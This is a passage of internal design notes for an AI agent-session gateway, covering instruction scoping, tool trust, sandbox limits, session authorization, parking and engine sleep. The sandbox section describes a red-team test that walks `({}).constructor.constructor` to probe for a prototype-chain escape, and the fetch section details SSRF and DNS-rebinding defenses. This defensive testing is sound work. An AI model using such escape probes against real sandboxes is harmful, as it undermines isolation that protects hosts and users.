  admits 0.149.0 (`>=0.149.0 <0.159.0`), and a binary predating the field would drop it silently.

## Instruction scope (`AgentConfig.instructionScope`)

- **`'cwd'` stops the ancestor walk through each engine's own setting, nothing else.** Claude gets
  `settings.claudeMdExcludes` (the SDK `settings` option, the CLI's flag tier) listing
  `CLAUDE.md`, `CLAUDE.local.md`, `AGENTS.md`, `.claude/CLAUDE.md`, `.claude/AGENTS.md` and
  `.claude/rules/**` for every strict ancestor of cwd (`engines/claude/instruction-scope.ts`);
  codex gets `project_root_markers = []` in the `thread/start` and `thread/resume` config overlay,
  so cwd is the project root. `settingSources` is untouched and stays operator-only.
- **`$HOME` is an ancestor, and `~/.claude` is the user's memory** when it is the CLI's config dir.
  Then the `.claude/*` entries are skipped at `$HOME` (and its realpath), so `~/.claude/CLAUDE.md` and `~/.claude/rules` keep
  loading; `~/CLAUDE.md` / `~/AGENTS.md` are excluded like any other ancestor file.
- **On a profile with its own config dir, `~/.claude` is someone else's folder, scope or not.** The
  CLI only treats `<config dir>/CLAUDE.md` as user memory; `$HOME/.claude/CLAUDE.md` then reads as a
  project `.claude/CLAUDE.md` at `$HOME`, an ancestor of every project, and the built-in AGENTS.md
  plugin's default mode ("AGENTS.md only where the project has no CLAUDE.md") skips every AGENTS.md.
  So every Claude session whose `CLAUDE_CONFIG_DIR` is not `$HOME/.claude` (compared by realpath)
  excludes `$HOME/.claude/{CLAUDE.md,AGENTS.md,rules/**}` (`foreignHomeExcludes`). Found 2026-10-20 on
  `silkweave-toby` (its own `CLAUDE.md` is a symlink to the personal one, which still loads: the
  matcher tests the unresolved path).
- **The CLI rewrites every backslash in a pattern to `/` before picomatch sees it**, so a glob
  character in a folder name can only be made literal with a class: `(` becomes `[(]`. A
  backslash escape silently stops the pattern matching (found against 0.3.293 with `app (old)`).
- **The excludes name files, not folders, so `@`-imports are untouched, but the CLI blocks imports
  outside cwd on its own.** A member's `@../../docs/CONVENTIONS.md` is dropped with or without the
  scope: headless sessions skip "external includes" until the project's
  `hasClaudeMdExternalIncludesApproved` (Claude Code project state, not a setting) is set; passing
  it through `--settings` does nothing. Imports inside cwd load. With a `CLAUDE.md` in cwd, the
  built-in AGENTS.md plugin's default mode skips AGENTS.md files entirely (verified 0.3.293).
  Codex has no `@`-imports at all.
- **It merges, never replaces.** Host `extraOptions.settings` keeps its own `claudeMdExcludes`;
  a settings *file path* there cannot be merged and the runner throws rather than drop one side.
- **Host-only and transient, like `brief`.** It is on `AgentConfig` (durable in `agents.json`) and
  `EngineRunnerConfig`, never on `CreateSessionRequest`; the factory re-reads it from the agent on
  every build (`agentInstructionScope`), so a wake or restart carries it and a PATCH lands on the
  next build. Verified live 2026-10-20: Claude CLI 0.3.293 and codex 0.162.1 app-server, root
  file dropped, cwd file kept.

## Tool trust & the sandbox

- Tool trust is a boundary, not decoration: only `sandboxed` tools may leave the server, declared
  without `execute` (the AI SDK halting on those is the seam). MCP and any secret-bearing tool is
  `authoritative`; bridging one would let a browser forge authoritative results. `withMcpTools`
  throws on a name collision for that reason.
- Sandbox guest limits are interpreter-enforced, but the interrupt deadline cannot preempt time
  inside a host function: every granted capability needs its own timeout
  (`QuickJsExecutor#fetchText`, `fetchTimeoutMs`, default 10000ms, independent of the guest's own
  deadline; confirmed in `core/src/executors/quickjs-executor.ts`). Host and guest values cross by
  value only; never hand the guest a host object by reference: that prototype-chain leak is the
  CVE-2026-5752 failure shape, and `packages/sandbox/test/run-script.test.ts` pins it with a red
  team case walking `({}).constructor.constructor` to a `globalThis` that stays inside the guest
  realm.
- **The guest's memory limit bounds one string, not how many it copies out.** Every `__host_*`
  function reads its string arguments through `guestString`, which refuses a non-string (the globals
  are callable directly, past the prelude's `String()` coercion) and checks the length *before* the
  copy (`maxHostStringBytes`, 8 MiB). `createVfs` caps each file (8 MiB), the file count (1000) and
  the total (32 MiB) in UTF-8 bytes, counting a host seed without ever refusing one, and throws a
  `RangeError` the guest sees as an ordinary exception. Console output past `maxLogBytes` (1 MiB) is
  dropped behind one `warn` marker line rather than thrown, so a chatty script still returns its value.
- Host tools go in through `createEngineSession({ tools })` with a stated trust; contradictions are
  refused at assembly, not runtime: a `sandboxed` tool carrying `execute` would run in-process with
  the gateway's authority; an `authoritative` one without `execute` would park the turn on a call no
  executor claims. `mcpTools` cannot express a sandboxed tool at all: everything in it is
  authoritative by construction.
- AI SDK MCP lives in `@ai-sdk/mcp` (not `ai`) as of v7, imported lazily, supports http/sse only:
  stdio is rejected explicitly (confirmed in `core/src/engines/provider/session.ts`). Claude-engine
  sessions still do stdio, since the CLI spawns those itself.
- **A stateless MCP server must answer `GET` with 405.** The client opens the SSE stream with a
  `GET` before sending anything; mounted under a framework's default 404 the connect fails with an
  error naming neither the method nor the route. Every embedder mounting a POST-only server hits
  this.
- **A declared MCP server that didn't connect refuses the build.** `profile.session.mcpServers` is
  a declaration; honouring it partially means the session reports healthy while the agent
  apologises through every request that needed the server. `connectMcpTools(…, { required: true })`
  fails at connect time instead. Hand the connection to `createEngineSession` as `mcp`, not just
  `mcp.tools`: a tool set alone can't tell "connected, exposes nothing" from "never connected".
- The provider engine's `mcpStatus` capability is `true` and `AiSdkRunner.mcpServers()` always
  answers: an empty list when no MCP was wired, never `undefined`. Undefined becomes a 501, "this
  engine cannot tell you", and this is the one engine that always can.
- `web_fetch` is layered: `createWebFetch` (core) does the SSRF-guarded fetch (DNS-resolved,
  private/link-local denied per redirect hop; cross-host redirects surface a notice instead of
  following; 15-min page cache by URL), and the digest pass runs on the session's own model via
  `AiSdkRunner.generateDigest`, which adds its tokens into `#turnAccum`: any extra model call
  outside that method loses tokens from the turn's accounting. The default transport is
  `guardedFetch` (node:http/https, never following a redirect), whose `lookup` refuses a private
  answer at connect time, so a DNS-rebinding second answer cannot race the pre-check; a host that
  supplies its own `fetchImpl` gets the pre-check only and owns the rest. `isPrivateAddress` parses
  with `net.isIP` and judges every IPv6 form that embeds an IPv4 address by that address, because
  WHATWG normalises `[::ffff:127.0.0.1]` to `[::ffff:7f00:1]`, which the old dotted-quad regex never
  matched: IPv4-mapped, IPv4-translated, `::/96`, NAT64 `64:ff9b::/96` (and the `/48` local-use
  block), 6to4 `2002::/16`, Teredo, link-, site-local and multicast. `QuickJsExecutor`'s default
  `fetchText` reuses both: every redirect hop is re-checked against its allowlist *and* the
  private-address guard, and the body is capped (`fetchMaxBytes`, 1 MiB).
- `deliver_file` exists only when `onFileDelivered` is wired; `createEngineSession` grants it by
  default (`capabilities.deliverFiles: false` withholds it). Delivered files are downloadable only
  while the session lives: in-memory VFS.
- **`sandboxedProviderProfile()` adds no mechanism: the empty arrays are the whole thing**
  (confirmed in `packages/server/src/lib/sandboxed-profile.ts`). `capabilities: []` and
  `mcpServers: []` already mean what they mean, and `createToolContext` already withholds a tool
  whose backend the host did not inject; forgetting the empty array is a profile that looks
  sandboxed and still grants `deliver_file`. A session under it can run untrusted JS in the WASM
  guest under the interpreter's own timeout/memory limits and read+write the session's in-memory
  VFS; it cannot touch a host path, spawn a process, reach the network, deliver a file, or use MCP.
  It authorizes nobody (that's `scope` + `authorizeSession`), and it does not make the model's
  input trustworthy: a sandbox bounds what a tool can reach, not what a prompt can talk the model
  into asking for.

## Session scope (embedded deployments)

- **Scope is not `meta`.** `meta` is free-form, client-settable and echoed; an enforcement rule
  whose input the caller supplies is not an enforcement rule. `scope` is validated at the door,
  merged with the principal's (a scoped caller may add narrower tags, never contradict its own:
  403), and written by no route afterwards. `UpdateSessionRequest` must stay scope-free.
- **A runner that forgets to echo `config.scope` is invisible to every check and therefore visible
  to everyone.** `buildRunner` (the one chokepoint for create, dormant rebuild and parked rebuild)
  asserts the runner's `info().scope` equals the config's, and the server re-stamps the scope onto
  whatever the host's `buildRunnerConfig` hook returned.
- **The WS attach checks scope before `parking.ensureLive`.** Waking rebuilds the runner and
  reconnects its MCP servers; doing that for a caller about to get a 404 spends the session's
  resources on someone with no claim to it. Checked again after the wake, since that socket can
  drive the session.
- **The default rule's asymmetry is intended**: a session may carry keys the principal says
  nothing about, but a session missing a key the principal pins is not that caller's. A session
  with no scope is invisible to a scoped principal (the right fail direction, so sessions predating
  the feature never leak into an end user's list). `scope: {}` on a principal pins nothing, so it's
  unrestricted like an absent one; never read `{}` as "sees nothing".
- **Scope is on the wire, and that is a decision.** `SessionInfo.scope` is what makes parked and
  dormant records carry it for free, what lets `parking.listInfo()` be filtered without a sidecar
  map, and what lets a notification observer route per user. The cost: any principal the policy
  admits sees the tags, so an embedder should use opaque ids, not names it wouldn't show that
  audience.
- **Jobs are the queue's copy of the same tags** (`JobInfo.scope`, stamped at `submit`). Without
  them the queue is a side door into an unscoped session. Once a run has started the live session's
  info is the subject; before and after, `canSeeJob` hands the predicate a stub built from the job
  (id, scope, profile, cwd) rather than falling back to the default rule, which would be wrong in
  the dangerous direction: a policy narrower than tag-match could list and cancel a peer's queued
  job. Wherever the predicate exists, it is the only rule.
- **Declaring `authorizeSession` withdraws the unscoped-means-operator default.** Operator-only
  surfaces key on `isOperator`, which is `scope === undefined && no policy`, so a host that writes
  a policy over its own principal shape and never sets `scope` would otherwise read as "everyone is
  the operator" and serve `/fs/*` and the queue firehose to end users. With a policy declared,
  operator principals must say so: `operator: true` (`operator: false` forces the other way). A
  scoped principal can still read `GET /profiles`, gated by `allowedProfiles`, a separate opt-in.
  The per-profile config snapshot is withheld from a non-operator.
- **A policy that throws has not said yes.** `canSee` catches and returns false rather than 500ing
  the route: one surprising row must not turn a hundred-row list into a page-wide error.
- **The queue firehose has no per-socket filter.** `/queue/ws` fans every job's events (prompts,
  progress previews, result text) to every socket, so a scoped principal is refused it outright
  rather than handed other scopes' runs. Same for `/queue`, `/sdk-sessions` (the operator's on-disk
  engine store) and `/fs/*`.
- **An idle provider session still does not survive a gateway restart.** Dormancy needs
  `capabilities.resume`, which provider sets `false`, and `park()` refuses unless the loop is
  resting on deferred calls. For an embedded deployment on k8s, conversation lifetime is pod
  lifetime unless the embedder rebuilds the thread itself. Park-at-rest for the provider engine is
  not built.

## Parking & bridged execution

- **`AiSdkRunner.clearContext()` refuses while tool calls are outstanding.** A parked call's result
  is owed by a client that may answer days later, and the messages it would splice into are exactly
  what a clear drops. `interrupt()` fails the parked calls and finishes the turn; only then can the
  clear run.

- **A `RunnerSnapshot` must round-trip `JSON.stringify` unchanged, `state` included.** The engine's
  continuation state is typed `unknown` on purpose (`packages/server` never resolves a model SDK,
  so nothing type-checks it). A `Date`, `Map` or typed array inside it rehydrates as something
  else; the bug only shows up under a durable `SessionStore`, after a restart, as a session that
  comes back subtly wrong.

- **`parking.touch()` writes both record kinds.** It calls `#rememberDormant` and `#persistLive`;
  each no-ops for the engine it does not apply to (no `resume` capability, or no `snapshot()`).
  Dropping either half loses one engine's write-through: with only the dormant half, a renamed
  provider session lists correctly until the next restart, then comes back under its old title.

- **A session outlives its runner two ways, and they are not interchangeable.** Parking preserves
  mid-task state as a `RunnerSnapshot`; `Runner.park()` is optional because only `AiSdkRunner`
  implements it (claude and codex run behind a binary that owns its own process state). Those two
  get dormancy instead: a `DormantSessionRecord` (id, `sdkSessionId`, config, plus `info`/`profile`/
  `savedAt`, but no transcript). Rehydration is an ordinary create with `resume` set; the transcript
  comes back from the engine's own store as `replay: true` events. Do not try to unify the two
  paths, and do not read "park everything on SIGTERM" as a plan: for claude and codex, `park()`
  returns nothing.
  - **Records are written continuously, never on shutdown.** A shutdown hook is exactly what
    `kill -9`, an OOM or a pulled cable skip. `system_init` is the earliest a resume is possible;
    every non-park status change refreshes the record after that.
  - **`listInfo` skips a record whose id the registry holds**, or a live session's dormant record
    (which always exists) would make the merged `GET /sessions` list it twice.
  - **The `session_closed` discard is skipped while the manager is `#closed`.** `registry.remove`
    (DELETE) and `registry.closeAll` (shutdown) both close runners with reason `'server'`, so the
    only thing separating "this session is over" from "this process is over" is that
    `parking.close()` sets its guard first. Drop it and a graceful restart discards the records it
    was meant to preserve.
  - **The discard is also skipped from the start of a drain (`parking.beginShutdown()`).** A stop
    signal sent to the whole process group (VS Code Host Mode signals `-pid` for npx, ctrl-c in a
    terminal) kills every engine child at once, while the gateway is still draining. Each runner
    then closes with `'error'`, before `close()` sets `#closed`, and the discard cleared the
    runtime of every awake session (cards listed `failed`, nothing to resume; 2026-11-04). The
    writers stay open during the drain, so drained turns still persist. Explicit closes (DELETE,
    end) call `parking.discard` themselves and are unaffected.
  - **An engine that dies with `'error'` after a completed turn is retired, not discarded**
    (`#retireCrashed`): the dormant record stays, the dead runner is evicted, and the list shows
    the session asleep; the next open resumes it. Gated on a `turn_result` seen by this manager,
    **or on the runner being a wake of a stored record** (`#resumed`, set in `#rebuild`), because a
    death before any turn of a *fresh* session is a failed start (the cut's `startFailed` path reads
    it) or a deliberate refusal (`requireApiKey` fails the runner at `system_init`), and both must
    still read `failed`. A woken session that dies before its first turn (2026-11-20: SWP-UI's resume
    hit a `pnpm install` that had the native binary mid-swap, and the discard ended a good
    conversation for good) stays dormant **and** keeps the failure on the record
    (`SessionStore.save(record, failure)`), so it reads Failed until the next wake saves a runtime. Sockets on the dead runner are left alone, never forced to reattach: an automatic
    wake of an engine that crashes on resume would loop. A clean stream end closes with
    `'server'` and is still discarded.
  - **`close()` must close the session sockets, not just the queue ones.** `wss` is a `noServer`
    instance: `wss.close()` neither closes nor terminates its clients, and `server.
    closeAllConnections()` does not reach upgraded sockets. The close path sends a close frame to
    every `wss.clients` entry, force-terminates stragglers after `SOCKET_CLOSE_GRACE_MS` (250ms),
    and awaits both `wss.close()` and `server.close()` (`Promise.all`) before resolving, bounded by
    `CLOSE_DEADLINE_MS` (1s) regardless of runtime drain-order differences between Bun and Node.
    `close()` is idempotent by contract (`closing ??=`, returns the first promise); the CLI's
    second-signal path does not rely on a second `close()` being re-entrant.
  - **The drain never waits on `awaiting_approval`.** `server.drain()` lets running turns reach idle
    before `close()`, but a session blocked on a human will not resolve on its own; it is named in
    the report and left behind. It sorts sessions with protocol's `sessionState`, the same
    vocabulary as the session list and `workerdeck guard`, deliberately not a second spelling of the
    busy set. Draining is a courtesy, never a correctness requirement: records are written
    continuously, so a hard stop already loses nothing.
  - **Waking one re-runs `buildRunnerConfig`.** `env` is not on the durable-config allowlist and
    never reaches disk, so a claude profile's `CLAUDE_CONFIG_DIR` pin must be re-derived from the profile,
    not read back from the stored config.
  - A park's record is consumed on wake; a dormant one (and a live one) is refreshed in place,
    because the session will need it again next time the process dies. Consuming a live record
    opens a window from attach to next turn where the session exists nowhere durable: a user who
    opens a session, reads it and types nothing loses it to a redeploy, silently.
- **The provider engine's restart story is `snapshot()`, not dormancy, and it is off by default.**
  Dormancy remembers an engine session id to resume from; a provider session has no engine store
  behind it, so its record carries the state itself. `Runner.snapshot()` shares `park()`'s builder
  but skips `park()`'s teardown: it refuses a turn in flight and pending in-process executions
  (whose results die with the process), and allows the idle case `park()` exists to refuse.
  `parking.persistLive` writes it through on `turn_result`, `model_changed` and
  `permission_mode_changed`; the record is `kind: 'live'`, rebuilt lazily on first attach like a
  dormant one.
  - **The write must not be synchronous in the `turn_result` listener.** The event fires from
    inside the turn, before the `finally` that clears the abort controller, so a `snapshot()` called
    straight from the listener sees a turn in flight and refuses every time, silently. `#queue`'s
    microtask hop is what puts the write after; removing that hop for "simplicity" produces a
    write-through that never writes.
  - **The persisted log drops stream deltas** (`snapshotRetains` in protocol: `body.type !==
    'stream_delta'`). Safe because a delta is superseded by the `assistant_message` that flushes it
    (including on the interrupt path) and because `transcriptActivity(stream_delta)` is 0, so a
    restore's recomputed `activityCount` is bit-identical. This rule is provider-only: a Claude
    log's thinking blocks arrive empty and are backfilled from the delta stream, so applying the
    same rule there would erase every thought.
- **A restored session must not schedule a turn.** `AiSdkRunner.start()`'s restore branch schedules
  nothing. An interrupted turn leaves the message history ending on the user (the catch path
  flushes a partial `assistant_message` for the transcript but never pushes the model's response
  messages), so `#runTurn`'s "already answered" guard would pass and the woken session would re-run
  the killed turn, unprompted, on first attach. `park-restore.test.ts` pins it.
  - **The wake must clear `prompt`, and carry the title as it does.** `prompt` is the session's
    opening prompt and persists in the record; `SessionRunner.start()`/`CodexRunner` send it
    unconditionally, so a session created with one used to re-run it as a fresh turn on top of the
    replayed thread. `AiSdkRunner.start` guards its own rehydration (`if (this.#config.restore)`);
    claude and codex rehydrate by `resume`, which unlike `restore` is a public request field
    (`createSession({ resume, prompt })` legitimately means "continue, and here is the next thing").
    So the suppression lives at the wake site in `rebuild:`, never in a runner. `sessionTitle()`
    derives from `prompt` when `meta.title` is unset, so the wake passes `record.info.title` as
    `fallbackTitle`, or the session comes back nameless. **Never into `meta.title`**: that is the
    host-rename slot, and a record saved before the CLI's title arrived would freeze the truncated
    prompt as a rename and stop the engine-title poll for good. A promptless claude resume polls
    the engine title at start (off `config.resume`), since it names no session until a turn.
  - **A rename must re-save the record, and the record must carry the runner's live `meta`.**
    `setTitle()` writes the runner's `#config`, which `SessionParkManager.#configs` never sees, and
    the wake rebuilds from `record.config` while discarding `record.info`, so a rename used to
    survive the listing and die on wake. `#rememberDormant` persists `{ ...config, meta: info.meta
    }`, and `PATCH /sessions/:id` calls `parking.touch()` because a rename emits no event and
    nothing else would trigger a save. A parked session 409s the PATCH: it has no runner to carry
    the change.
- **A job's queue state follows the runner's park, never precedes it.** `onParking` is the veto
  (the server wires `queue.canParkSession`, which commits nothing), `runner.park()` runs, and only a
  snapshot it actually returned reaches `onParked` (`queue.onSessionParking`: slot freed, clock
  stopped, `job_parked`). `AiSdkRunner.park()` may return `undefined`, and committing first used to
  free a slot for a run that was still running, so a second job started beside it. An embedder that
  wires `onParking` straight to `queue.onSessionParking` keeps the old order and the old race.
- `#settled` (the executions already answered, for the `applied: false` idempotency reply) is
  bounded at 4096 entries, oldest first: a long-lived gateway otherwise grew it by one per deferred
  call forever. A duplicate delivery older than that answers 404, as it does after a restart.
- A `discard` reached from the `session_closed` arm reports a failing `store.delete` through
  `onError` (`phase: 'discard'`) instead of leaving an unhandled rejection.
- Parking is a persistence boundary, not an ending: `park()` emits `status_changed: 'parked'` and
  never `session_closed`, the snapshot happens after that emit and keeps the seq counter (a
  rehydrated runner continuing at a reused seq is silently dropped by the reducer's and client's
  `seq <= lastSeq` dedupe), and it refuses while a leg is in flight or any pending call is
  non-deferred. The runner announces the park only once every call of a batch has been dispatched;
  parking on the first `execution_dispatched` would strand the batch's remaining calls, which
  dispatch into a discarded runner.
- The engine's `state` inside a snapshot is opaque on purpose (typing it would drag `ai`'s
  `ModelMessage` into `packages/server`). `registry.evict()` (not `remove()`) drops a parked runner
  without closing it. A rebuild that ignores `EngineRunnerContext.restore` produces a fresh id and
  is refused with a loud error rather than silently forgetting the task.
- A durable `SessionStore` persists the record's config through an **allowlist**, not a denylist:
  `toDurableRecord` keeps the wire fields (`pickCreateSessionRequest`) plus the named host fields a
  rebuild reads back (`epoch`, `pathToClaudeCodeExecutable`, `defaultApprovalTimeoutMs`,
  `backfillHistory`, `createdByOperator`, `codexHome`, `codexPathOverride`, `maxSteps`,
  `executionLimits`), and drops everything else: functions JSON would eat silently (`queryFn`,
  `historyFn`, the `peers`/`shells` handles), `env` (credentials; no store may ever hold it),
  `extraOptions`, `instructions`, `pricing`, and any key a host's `buildRunnerConfig` added. A new
  host-side config key is therefore ephemeral until someone adds it to the list on purpose, which is
  the direction a denylist got wrong. The allowlist is applied on save only: a record written under
  the old denylist loads unchanged and is narrowed the next time it is saved. Nothing is lost for
  credentials, because a rebuilt provider session resolves them through `createEngineRunner` from
  the live environment on every build. A host must resolve live values in the factory, not smuggle
  them into `config` for its factory to read back.
  - **Request MCP servers are persisted whole, secrets included.** `mcpServers` is a wire field, and
    a stdio server's `env` or an http server's `headers` routinely carry a token. A dormant wake
    re-runs `buildRunnerConfig` from the stored request, so the woken session reconnects to exactly
    the servers it was created with; stripping the secrets would wake it into servers that refuse
    it. The store is 0600 under a 0700 dir for this reason among others. A host that must not have
    MCP tokens on disk should declare those servers in its own config (resolved live) rather than
    per request, or run without a durable store.
- Store operations are serialized per session (`SessionParkManager#queue`); that ordering is
  load-bearing once writes are real I/O. `#park` must evict before the save completes, or an attach
  in between binds a client to an inert runner, leaving a window where the session is in neither the
  registry nor the store: a delivery reading past it 404s the caller and files the execution as
  settled with nothing alive to wake it; a `discard` reading past it deletes nothing and lets the
  save resurrect a closed session. Read paths (`get`, `listInfo`) queue behind the write for the
  same reason.
- Re-arming a watchdog at `hydrate()` uses `max(expiresAt, now + expiredGraceMs)` (default 60s), so
  a deadline that lapsed during a restart does not fire at t=0 before a retrying delivery can land.
  A file store is single-process (two servers over one directory both hydrate and rebuild), its
  `list()` reads every transcript into memory, and its directory is plaintext transcripts (written
  0600 under a 0700 dir). Two things a restart does not carry over: `#settled` is in-memory, so a
  duplicate delivery after a restart 404s rather than returning `applied: false`; and a parked job's
  queue-side record belongs to the `QueueAdapter`, so a durable `SessionStore` under the bundled
  in-memory adapter wakes a session no job is waiting on.
- **The dormant write is asynchronous, and the two engines do not get one at the same moment.**
  `#rememberDormant` runs on `system_init` and every non-park `status_changed`, so a claude session
  has a record from its first moments. Codex emits no `system_init` at all, so its first record
  rides the post-turn `status_changed`; kill the gateway inside that window and the row is gone, not
  merely un-resumable. An earlier write would find nothing anyway: `info().sdkSessionId` is
  withheld until a turn has reached codex (§Codex, thread materialization), because a thread id
  with no turn behind it has no rollout and would wake into an unrecoverable session. Verified with
  `pnpm smoke:restart codex`, which waits for the record on disk rather than racing it.
- **A swept engine store fails quietly.** Delete the CLI's own transcript behind a dormant record
  and the attach still succeeds: the row lists, the socket opens, the transcript comes back empty
  (a dormant record backfills from the engine, which now has nothing), and the next turn is simply
  never answered. The record staying is deliberate (the failure may be transient), but nothing
  reports "this session's engine state is gone", so it reads as a hang. Reproduce with
  `pnpm smoke:restart claude swept`.
- **Never put `ANTHROPIC_API_KEY` in a gateway's environment when the profile is meant to run on a
  subscription.** The CLI takes the key, `plan_info` and `rate_limit` stop arriving, and turns
  silently never complete, indistinguishable from a hang. `smoke/restart.ts` deliberately does not
  pass `--env-file-if-exists=.env`, unlike its neighbours.
- Bridged tool calls: the server asks the first attached client and fails dispatch fast when none
  is attached (autonomous jobs never bridge). Results are idempotent by `executionId`: a late
  answer racing a timeout must not error the client or re-open a settled call. The server feeds
  every bridged result into the session runner's optional `settleExecution` before the host's
  `bridge.onResult` observer; operators do not wire that loop themselves. A runner whose id is not
  known yet at assembly time reaches its bridge executor via a dispatch-time delegate on
  `call.sessionId` (see `smoke/sdk-client.ts`). The browser guest engine loads on first bridged
  call, never at import (it is ~2 MB); keep it an optional peer dep.
- **Every resumable session has a dormant record from its first event, engine id or not.** A record
  without `sdkSessionId` wakes into a fresh engine conversation (`rebuildRunner` in `server.ts` also
  drops `forkSession`), so a session that never ran a turn (a named session created idle, a cut's
  n+1 before its first message) comes back after a restart under its id. Such a record is never
  proof that a first message arrived: the record's `pendingPrompt` state says that (§ Conversation
  cut).
- **A `conversation_reset` must re-write the record, and nothing else will.** No `status_changed`
  follows a clear, and `#persistLive` is otherwise driven by `turn_result`, so the reset arm calls
  both `#rememberDormant` and `#persistLive`. The dormant record names the just-cleared conversation
  (re-saved under a freshly adopted engine session id on claude; re-saved without one on codex,
  whose fresh thread is not resumable until a turn has run on it, and whenever the engine has no id
  yet); the
  live record carries the transcript, so skipping the second call leaves the pre-clear messages
  on disk until the next turn ends. Either omission means a restart in that window wakes the session
  straight back into the transcript the user threw away.

## Reasoning effort (`effort_changed`, `set_effort`, `effortDefaults`)

- **Claude: the CLI is the only truth about effort.** The SDK's `init` message carries no `effort` in
  SDK mode (it is a Remote Control field), so the runner asks `getSettings()` (in the SDK runtime,
  absent from its `.d.ts`, hence `SettingsQuery`) for `applied.effort` after the query opens, at
  every `init`, after `set_model`/`set_effort`, and inside `session_info`. That value already
  reflects org caps, `maxEffortLevel`, a level the model lacks (`max` runs as `high`) and the
  model's own default (`medium` on opus/sonnet/fable 5.x, `null` on haiku), none of which the
  gateway could compute. It needs no API call, so it works before the first turn.
- **A live change is `applyFlagSettings({ effortLevel })`; `null` goes back to the model's
  default.** It does not survive the child, so the runner keeps `#effortRequest` and passes it as
  the `effort` option on a wake from engine sleep. A dormant wake rebuilds from the stored create
  config and so starts on the model's default, exactly as it already does for a runtime model change.
- **Codex knows its effort only once the thread opens.** `thread/start`/`thread/resume` return the
  resolved `reasoningEffort` (from `config.toml`); before that `info().effort` is absent, which the
  VS Code badge shows as `default`. A level is sent per `turn/start`, so `set_effort` is allowed
  mid-turn and applies from the next turn; a model switch drops an explicit level the new model's
  catalog row does not list rather than letting the binary refuse the turn.
- **Default resolution order:** an explicit `reasoningEffort` on the create, else the configured
  default for the model, else the engine's own. The map is keyed by catalog value or resolved id,
  and an alias key (`opus`) also matches a session that started with no model and resolved to that
  row's `resolvedModel`. On a model switch, a configured default for the new model always applies;
  without one, an explicit choice (`set_effort` or the create field) carries over, while a level
  that came from the old model's default is dropped back to the engine's.
- `SessionInfo.effort`: a string is the level, `null` means the model takes none (hide the
  control), absent means not known yet. Clients must keep the three apart.

## Engine sleep (`Runner.sleep`, `engine_sleep`, `engineSleepAfterMs`)

Sleep stops a live session's engine child (and the child's stdio MCP servers) while the runner stays
in the registry, attached and listed. It is **not** parking and **not** dormancy: the log, its seqs
and its epoch carry on untouched, so unread counts, bookmarks and scroll anchors survive it, where a
dormant wake starts a fresh log.

- **Attaching never wakes; only something that must reach the engine does.** A message (and so
  `/clear` on claude) wakes it. MCP status answers from nothing while asleep, the MCP actions refuse
  with a reason, `interrupt` and `stopTask` are no-ops, `setModel` and `setPermissionMode` are
  stored and applied as query options at the wake. Waking on attach was the rejected design: merely
  opening the session in VS Code would have spawned the child again.
- **Refused, never queued.** `sleep()` answers `{ ok: false, reason }` unless the session is `idle`
  with no pending approval, no compaction in flight, no running subagent or CLI-owned background
  task (`task_started` records, which include background Bash: they die with the process), no
  message buffered in the `InputQueue` nor (on a CLI that stamps) one it read and has not answered,
  and, on claude, a conversation to resume (`sdkSessionId`).
  Held local commands (`$` output) live on the runner, not the query, and are carried to the next
  message as before.
- **Claude: a query that is no longer `#query` has been put to sleep.** `#pump` drops its messages,
  swallows what it throws on the way out and does not treat its end as `session_closed`. Any other
  end of the stream is still the session closing. The wake opens a new query with `resume:
  sdkSessionId`, `forkSession: false` (a fork would mint a new id every wake), the current model and
  permission mode, and no backfill: the log already has the transcript.
- **The cost boundary is the rebuild boundary, inside one runner.** `CostLedger.restartProcess()`
  turns what the sleeping process reported into the pending share that the woken process's first
  cumulative reading is judged against, the same `carryUnlessRestored` rule as a rebuilt claude
  process (see §Claude engine). Codex reports deltas and needs nothing.
- **Codex** closes its app-server connection after clearing `#connection`, so `onClose` finds
  nothing to fail; the next turn reconnects and `thread/resume`s with `dynamicTools` re-declared,
  the path a crashed child already took. A codex session with no child at all may still be put to
  sleep: there is simply nothing to stop.
- **`engine_sleep` is not activity.** `EventLog` does not move `lastActivityAt` for it, or an idle
  timeout would reorder every session list hours after the work stopped. Its replay coalesce key is
  `engine_sleep`, so an attach replays the latest value only. Dormant and live records strip
  `engineAsleep` when written; the listing adds it back to every dormant record, which has no child.
- **A dormant wake comes back asleep.** `rebuildRunner` sets `startAsleep` on the config (after the host's
  hook, like `epoch`), so attaching after a restart backfills the transcript and stops there: claude
  opens no query, codex closes the app-server it read the history through. The first message spawns
  the engine. Until then a claude session has emitted no `capabilities`, so a client that attached
  to it has no slash commands or model list for it yet. A fork (`forkSession`) and a session with
  a prompt or a buffered message start awake.
- **A resumed claude session knows its conversation before the CLI says so.** `system_init`, which
  names `sdkSessionId`, only arrives with the first turn, so the runner seeds it from
  `config.resume` (unless it forks). Without that, a session woken from dormancy reported no
  `sdkSessionId` until its first turn: sleep refused it, and the parking service (which reads `info()`)
  had no conversation to persist for it, the same rule codex follows with `#resumableThreadId`.
- **The idle timer only puts unwatched sessions to sleep.** `EngineSleepTimers` arms on every
  `status_changed` and on every socket detach, and fires only when the session is still `idle`, not
  already asleep, and `bridge.attachedCount` is 0. A refusal is silent and re-arms on the next
  idle. Off (`0`) by default. One instance per generation: a hot reload's `registry.evict` runs its
  detacher and the next generation's `onRegister` re-watches the carried runner.
- **What dies with the child:** "allow for this session" grants the CLI held, MCP server state (an
  open browser page, a logged-in session), and the prompt cache. The wake pays a CLI start, a
  resume and every MCP server starting again.

## Live tool output & backgrounding (`tool_output`, `backgroundTask`)

A running tool row shows its elapsed time (from the item's own `ts`, ui-only) and the tail of its
output; on claude it can be moved to the background. Plan and spike notes: gitignored
`_docs/plans/BACKGROUND-AND-LIVE-TOOLS.md`. Proven by the paid `pnpm smoke:background`.

- **`tool_output` is a whole tail, never a delta.** `ToolOutputTails` (core `lib/tool-output.ts`)
  keeps the raw tail, flushes at most every 400 ms per tool, and the event is coalesced per tool id
  in replay *and* in the log (`logCoalesceKey`), so a late attach needs one event and a long command
  leaves one 2 KB event behind, not thousands. Not in snapshots. Tails end at the tool's
  `tool_result`, at turn end, on sleep and on close.
- **Claude has no output stream in the SDK.** A foreground Bash call becomes a `local_bash` task
  (`task_started` with `is_backgrounded: false`, about 3 s in) and the CLI writes its output live to
  `<CLAUDE_CODE_TMPDIR or /tmp>/claude-<uid>/<cwd-slug>/<session>/tasks/<task_id>.output`, but only
  *names* that path once the call is backgrounded or settled (`output_file` is `""` for a foreground
  task). `engines/claude/task-output.ts` finds the file by listing the slug directories, never by
  re-deriving the CLI's slug, and gives up quietly after 3 s. A CLI that moves the file loses the
  tail, not the turn.
- **Backgrounding is `Query.backgroundTasks(toolUseId?)`**, the control request behind Ctrl+B. The
  blocked call returns at once ("Command was manually backgrounded by user…"), the turn carries on,
